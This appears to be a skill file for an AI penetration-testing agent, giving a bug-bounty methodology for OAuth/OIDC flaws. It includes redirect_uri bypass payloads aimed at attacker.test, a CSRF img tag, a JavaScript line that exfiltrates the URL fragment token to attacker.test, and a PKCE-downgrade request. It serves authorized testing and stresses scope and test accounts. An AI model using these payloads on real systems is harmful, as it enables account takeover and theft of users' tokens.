---
name: hunt-oauth
description: 'Hunts OAuth 2.0 / OpenID Connect authorization and account-linking flaws
  on web apps and SSO — the authorize/callback/token exchange and "Sign in with
  Google/Facebook/Apple/GitHub" features. Covers redirect_uri manipulation and
  validation bypass (path traversal, subdomain/suffix/prefix weak matching, open-
  redirect chaining, parameter pollution), missing or unbound state (CSRF on the
  callback → forced account linking and login CSRF), authorization-code leak and
  injection (code theft via Referer/open-redirect, code reuse, cross-client code
  swap), implicit-flow access-token theft in the URL fragment, PKCE downgrade and
  code-verifier omission, account pre-takeover and email-based linking confusion, and
  token leakage to attacker origins. Use when testing an OAuth/OIDC flow, manipulating
  redirect_uri, checking the state parameter, hunting account-linking takeover, or
  stealing a code/token. Activates for /oauth/authorize, /callback, redirect_uri=,
  response_type=token, code=/state= parameters, and social-login linking.

  '
domain: cybersecurity
subdomain: web-application-security
tags:
- OAuth
- OIDC
- SSO
- redirect_uri
- state-parameter
- account-linking
- code-injection
- implicit-flow
- PKCE
- account-takeover
- bug-bounty
- ATT&CK-T1190
- ATT&CK-T1528
- OWASP-A07
- OWASP-A01
version: 1.0.0
author: 'uphiago (recon-skills, MIT) — re-authored for Hannibal'
license: MIT
mitre_attack:
- T1190
- T1528
owasp:
- A07:2021-Identification-and-Authentication-Failures
- A01:2021-Broken-Access-Control
related_skills:
- hunt-open-redirect
- hunt-csrf
- hunt-jwt
- hunt-auth-bypass
- hunt-xss
---
# Hunt: OAuth 2.0 / OpenID Connect Flaws

## When to Use

Use this skill when the target authenticates or links accounts via OAuth 2.0 / OpenID Connect —
any "Sign in with Google/Facebook/Apple/GitHub" button, an SSO `/oauth/authorize` →
`/callback` → token-exchange flow, or a "connect your X account" linking feature. OAuth bugs are
high-value because they sit on the authentication path: a stolen authorization code or access
token, or a forged account link, is a direct account takeover.

Value is highest where a flaw yields code/token theft or attacker-controlled account linking.
Priority targets:

- Login/SSO flows where `redirect_uri` validation is loose (the #1 OAuth bug)
- Account-linking callbacks lacking a bound `state` (forced linking → ATO)
- Implicit flow (`response_type=token`) leaking tokens in the URL fragment
- New consumers of a shared IdP where account pre-takeover / email-confusion applies

**Authorization:** only test in-scope OAuth clients and IdP apps under a written engagement. These
flows move real credentials (codes/tokens) and can link/take over accounts — use only test
accounts you control as attacker and victim, register attacker `redirect_uri`s you own, and never
capture a real user's code/token. `redirect_uri` and SSRF-adjacent tests cause the server/IdP to
emit secrets to addresses you choose — confirm scope first.

## Prerequisites

- Two accounts (attacker + victim) and an IdP test app you can configure.
- Burp (Proxy + Repeater) to intercept and tamper `authorize`/`callback`/`token` requests.
- An attacker-controlled web host to receive redirected codes/tokens, plus a listener to log
  `Referer`/fragment leakage.
- Knowledge of the flow type (`response_type=code` vs `token`) and whether PKCE is in use.

## The Token/Takeover Gate (read first — non-negotiable)

**A tolerated `redirect_uri` or a missing `state` is a precondition, not a finding. An OAuth
claim requires demonstrated code/token theft or an actual account takeover/forced link.**

**NOT confirmation:**
- The authorization server *accepted* a modified `redirect_uri` but redirected back to the
  legitimate app (no secret left the trust boundary).
- "`state` is missing" with no demonstrated forced-link or login-CSRF effect.
- An `error=invalid_request` — that's validation working.

**IS confirmation:**
- A real authorization **code** or access **token** lands on your attacker-controlled host
  (callback redirect, `Referer` leak, or fragment), and you exchange/use it for the victim's
  context.
- A victim loading your link **completes an account link** to your IdP identity (you can then log
  in as them), or authenticates as the attacker (login CSRF) with confirmed effect.

**Workflow:** identify the flow → tamper one element (`redirect_uri`, `state`, `code`, PKCE) →
prove a secret reached you or a link/login changed the victim's account → only then claim. A
redirect the server tolerated but didn't act on is not impact.

## Workflow

### Step 1 — Map the flow
Capture the full sequence in Burp: `GET /oauth/authorize?client_id=...&redirect_uri=...&
response_type=code&scope=...&state=...` → IdP consent → `GET /callback?code=...&state=...` →
back-channel `POST /token`. Note `response_type` (code vs token), whether `state` is present and
bound, and whether PKCE (`code_challenge`/`code_verifier`) is used.

### Step 2 — redirect_uri manipulation (the core bug)
Test how strictly the registered `redirect_uri` is matched. Substitute, in turn:
```
redirect_uri=https://attacker.test/cb                 # wholesale swap
redirect_uri=https://app.target.com.attacker.test/    # suffix confusion
redirect_uri=https://attacker.test/.target.com        # naive contains-check
redirect_uri=https://app.target.com@attacker.test/    # userinfo confusion
redirect_uri=https://app.target.com/redirect?next=//attacker.test   # open-redirect chain
redirect_uri=https://app.target.com/callback/../../evil              # path traversal
redirect_uri=https://app.target.com/callback%2f%2e%2e%2fevil
redirect_uri=https://app.target.com/callback&redirect_uri=https://attacker.test  # param pollution
```
If the IdP issues a code/token to an attacker origin, the code/token is stolen → ATO.

### Step 3 — state parameter (CSRF on the callback)
Remove `state`, reuse a stale value, or supply a predictable one, then deliver the resulting
`/callback?code=ATTACKER_CODE&state=...` URL to a logged-in victim:
```html
<img src="https://target.com/oauth/callback?code=ATTACKER_CODE&state=PREDICTABLE">
```
If the victim's browser completes an attacker-initiated **link**, the attacker's IdP identity
becomes a login path to the victim's account (account-linking CSRF → ATO).

### Step 4 — authorization-code leak and injection
- **Leak via Referer/open-redirect:** if the callback page loads attacker-influenced content or
  redirects, the `code` can leak in the `Referer` header — capture it on your host.
- **Code reuse:** replay a used `code` at `/token`; it should be single-use.
- **Cross-client / cross-context injection:** inject a victim's `code` into the attacker's session
  callback (or vice versa) — if accepted, identities cross.

### Step 5 — implicit-flow token theft
For `response_type=token`, the access token lands in the URL **fragment** (`#access_token=...`),
which never reaches the server but is readable by client JS. Combine a loose `redirect_uri` or a
DOM/redirect leak to exfiltrate it:
```javascript
new Image().src = 'https://attacker.test/x?t=' + encodeURIComponent(location.hash);
```

### Step 6 — PKCE downgrade
If the client uses PKCE, test whether the server still accepts a token exchange **without** the
`code_verifier`, or with `code_challenge_method=plain` when `S256` was registered. A server that
doesn't enforce the verifier re-opens code interception:
```
POST /token  grant_type=authorization_code&code=...&redirect_uri=...&client_id=...   # no code_verifier
```

### Step 7 — account pre-takeover / email-linking confusion
Register an account at the target with the victim's email *before* they sign up, then have them
"Sign in with Google." If the app links by email without verifying ownership, the pre-created
local account and the victim's IdP identity merge → attacker retains access. Also test
unverified-email IdP responses and case/Unicode email normalization mismatches.

### Step 8 — confirm the takeover
Exchange a stolen code, replay a captured token against a protected API, or log in via the forced
link — and verify you reached the victim's account. For ID tokens, hand JWT validation gaps
(`alg`/`iss`/`aud`) to hunt-jwt.

## Bypass Reference

```
# redirect_uri validation   wholesale swap · suffix (.attacker) · @userinfo · path-traversal · open-redirect chain · param pollution
# state                     omit · stale-reuse · predictable → callback CSRF / forced link / login CSRF
# code                      reuse (should be single-use) · cross-client injection · Referer leak
# implicit token            #fragment exfil via loose redirect_uri or DOM leak
# PKCE                       omit code_verifier · downgrade S256→plain
# account linking            email-link without ownership verification · unverified IdP email · pre-takeover
# id_token                   weak alg/iss/aud validation → hand to hunt-jwt
```
The open-redirect chain is the most common real bypass — a tolerated `redirect_uri` pointing at an
in-app open redirect hops the code to the attacker. See hunt-open-redirect.

## Validation Gate (before reporting)

Confirm all three — the grounding gate:

1. **What can the attacker do now?** Demonstrate code/token theft or a completed account
   takeover/forced link: "a victim loading my link links their account to my Google identity, and
   I then log in as them," or "the IdP redirected the victim's `code` to my host and I exchanged
   it." A redirect the server merely tolerated is not impact.
2. **What does the victim lose?** Account access (ATO via stolen code/token or forced link),
   not "a parameter was missing." Name the account compromised and the access gained.
3. **Reproducible in 10 minutes from scratch?** Attacker + victim test accounts, the exact tampered
   `authorize`/`callback` URL, the receiving host capturing the secret (or the confirmed link),
   and login as the victim — no reliance on a code/token that has since expired.

## Key Concepts

| Term | Definition |
|------|-----------|
| **redirect_uri validation** | How strictly the IdP matches the callback URL; loose matching leaks codes/tokens to attackers |
| **state** | Per-request unguessable value binding the callback to the session — structurally a CSRF token |
| **Authorization code** | Single-use credential exchanged back-channel for tokens; theft/injection = ATO |
| **Implicit flow** | `response_type=token` returning the token in the URL fragment — high token-leak risk |
| **PKCE** | `code_challenge`/`code_verifier` binding the exchange to the initiator; downgrade re-opens interception |
| **Account-linking CSRF** | Forcing a victim's browser to complete an attacker-initiated link → attacker login path |

## Tools & Systems

- **Burp Suite (Repeater/Proxy)** — intercept and tamper authorize/callback/token requests
- **An attacker-controlled host + listener** — receive redirected codes/tokens and log Referer/fragment leaks
- **A configurable IdP test app** — drive both attacker and victim sides of the flow
- **hunt-jwt tooling (jwt_tool)** — validate `id_token` `alg`/`iss`/`aud` handling

## Common Pitfalls

- **Reporting a tolerated redirect_uri as the bug.** Acceptance is a precondition — show a code/
  token actually left the trust boundary (see the Token/Takeover Gate).
- **Missing-state with no effect.** Without a demonstrated forced-link or login-CSRF, it's
  informational — complete the chain.
- **Forgetting the open-redirect chain.** A strict-looking `redirect_uri` still leaks via an
  in-app open redirect — always test it.
- **Ignoring PKCE downgrade.** A client using PKCE can still be vulnerable if the server doesn't
  enforce the `code_verifier`.
- **Stopping at token capture.** Prove the token/code actually grants the victim's context, not
  just that it was emitted.

## Related Skills & Chains

- **hunt-open-redirect** — feeds the `redirect_uri` chain: a tolerated callback host plus an in-app
  open redirect hops the authorization code to the attacker.
- **hunt-csrf** — OAuth `state`/`RelayState` is structurally a CSRF token; missing validation is
  account-linking CSRF → ATO.
- **hunt-jwt** — OIDC `id_token` is a JWT; weak `alg`/`iss`/`aud` validation lets a forged token
  impersonate the victim.
- **hunt-auth-bypass** / **hunt-xss** — OAuth ATO is an authentication bypass; XSS on the callback
  page exfiltrates codes/tokens from the fragment or Referer.

---
*Adapted under MIT from the `recon-skills` project (github.com/uphiago/recon-skills),
re-authored into Hannibal's skill format. The upstream source was unavailable at authoring time;
this skill was written from established, accurate OAuth 2.0 / OIDC attack methodology
(redirect_uri validation bypass, state/CSRF, code leak/injection, implicit-token theft, PKCE
downgrade, and account-linking/pre-takeover).*
